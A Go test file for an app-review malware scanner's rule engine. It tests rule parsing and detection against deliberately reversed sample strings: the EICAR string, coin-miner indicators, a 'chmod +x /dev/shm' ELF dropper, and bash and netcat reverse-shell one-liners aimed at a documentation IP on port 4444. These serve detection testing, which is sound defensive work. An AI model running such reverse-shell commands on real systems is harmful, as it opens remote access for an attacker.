package appreview

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

// rev turns a string backwards. The malware samples are written so and
// turned at run time: whole, as literals, they would be in the test
// program as the signatures a host's anti-virus looks for (the compiler
// joins constant pieces into one string), and it kills the program
// (TestProgramsHoldNoRuleStrings).
func rev(s string) string {
	b := []byte(s)
	slices.Reverse(b)
	return string(b)
}

// The rules in the programs are rules/kario.yar: rules_gen.go is written
// anew (go generate ./appreview) whenever the rules change.
func TestEmbeddedRules(t *testing.T) {
	src, err := os.ReadFile(filepath.Join("rules", "kario.yar"))
	if err != nil {
		t.Fatal(err)
	}
	if builtinRules() != string(src) {
		t.Fatal("rules_gen.go is not rules/kario.yar: go generate ./appreview")
	}
}

// The rules shipped are all read by this engine, and each finds what it
// is for and leaves an ordinary app alone.
func TestBuiltinRules(t *testing.T) {
	rules, skipped, err := Rules("")
	if err != nil || len(skipped) > 0 || len(rules) < 5 {
		t.Fatalf("rules: %d, skipped %v, %v", len(rules), skipped, err)
	}
	eicar := rev(`*H+H$!ELIF-TSET-SURIVITNA-DRADNATS-RACIE$}7)CC7)^P(45XZP\4[PA@%P!O5X`)
	files := map[string][]byte{
		"main.js":      []byte(`import { fetch } from "kario"; fetch("https://api.example.com/notes");`),
		"eicar.txt":    []byte(eicar),
		"big.txt":      []byte(eicar + strings.Repeat(" ", 400)),
		"miner.js":     []byte(`const pool = "` + rev("//:pct+mutarts") + `pool.example:3333";`),
		"miner2.js":    []byte("// built on " + rev("giRMX") + " with the " + rev("XmodnaR") + " algorithm"),
		"lookalike.js": []byte("const " + rev("sreggirmx") + " = 1; // " + rev("sxmodnar")),
		"shell.sh":     []byte(rev("1&>0 4444/1.311.0.302/pct/ved/ &> i- hsab")),
		"nc.sh":        []byte(rev("4444 1.311.0.302 hs/nib/ e- v- cn")),
		"drop.bin":     []byte(rev("\x00\x01\x01\x02FLE\x7f ;x/mhs/ved/ x+ domhc")),
	}
	got := map[string][]string{}
	for _, m := range Scan(rules, files) {
		got[m.File] = append(got[m.File], m.Rule)
		if m.Engine != "kario" || m.Description == "" {
			t.Errorf("%+v", m)
		}
	}
	want := map[string][]string{"eicar.txt": {"eicar_test_file"}, "miner.js": {"coin_miner"}, "miner2.js": {"coin_miner"},
		"shell.sh": {"reverse_shell"}, "nc.sh": {"reverse_shell"}, "drop.bin": {"elf_dropper"}}
	for f, rs := range want {
		if !slices.Equal(got[f], rs) {
			t.Errorf("%s: %v, want %v", f, got[f], rs)
		}
	}
	for _, f := range []string{"main.js", "big.txt", "lookalike.js"} {
		if len(got[f]) > 0 {
			t.Errorf("%s matched %v", f, got[f])
		}
	}
}

// The engine's part of the language: strings with their modifiers, hex
// strings with wildcards and jumps, conditions; a rule beyond it is skipped
// and said so, a broken one refuses the file.
func TestRuleLanguage(t *testing.T) {
	src := `
import "pe"
rule text_mods {
  meta:
    description = "modifiers"
    score = 5
  strings:
    $a = "Secret" nocase fullword
    $w = "wide" wide
    $r = /ab+c[0-9]{2}/
  condition:
    ($a and not $w) or $r
}
rule hexes : tag1 tag2 {
  strings:
    $h = { 4B 41 ?? 49 [2-4] 4F }
    $j = { 01 02 [-] 03 }
  condition:
    any of them and filesize < 1KB
}
private rule header {
  condition:
    uint16(0) == 0x5A4D and uint8(2) != 0
}
rule modules {
  condition:
    pe.number_of_sections > 1
}
rule counts {
  strings:
    $a = "x"
  condition:
    #a > 2
}
rule sets {
  strings:
    $p1 = "one"
    $p2 = "two"
    $q = "three"
  condition:
    2 of ($p*) and all of ($q)
}
`
	rules, skipped, err := ParseRules(src)
	if err != nil {
		t.Fatal(err)
	}
	var names []string
	for _, r := range rules {
		names = append(names, r.Name)
	}
	if !slices.Equal(names, []string{"text_mods", "hexes", "header", "sets"}) || len(skipped) != 2 ||
		!strings.Contains(skipped[0], "modules") || !strings.Contains(skipped[1], "counts") {
		t.Fatalf("read %v, skipped %q", names, skipped)
	}
	files := map[string][]byte{
		"a": []byte("the SECRET is out"),
		"b": []byte("secrets are kept"),
		"c": []byte("w\x00i\x00d\x00e\x00 and a secret"),
		"d": []byte("xxabbbc42"),
		"e": []byte("KA\xffI12O"),
		"f": []byte("KA\xffI123456O"),
		"g": append([]byte{1, 2}, append(make([]byte, 300), 3)...),
		"h": []byte("MZ\x01"),
		"i": []byte("MZ\x00"),
		"j": []byte("one two three"),
		"k": []byte("one three"),
	}
	got := map[string][]string{}
	for _, m := range Scan(rules, files) {
		got[m.File] = append(got[m.File], m.Rule)
	}
	want := map[string][]string{"a": {"text_mods"}, "d": {"text_mods"}, "e": {"hexes"}, "g": {"hexes"}, "h": {"header"}, "j": {"sets"}}
	for f := range files {
		if !slices.Equal(got[f], want[f]) {
			t.Errorf("%s %q: %v, want %v", f, files[f], got[f], want[f])
		}
	}
	for _, bad := range []string{
		`rule r { strings: $a = "x" condition: $b }`,
		`rule r { condition: }`,
		`rule r { strings: $a = 5 condition: $a }`,
		`whatever`,
	} {
		if _, _, err := ParseRules(bad); err == nil {
			t.Errorf("%q read", bad)
		}
	}
}
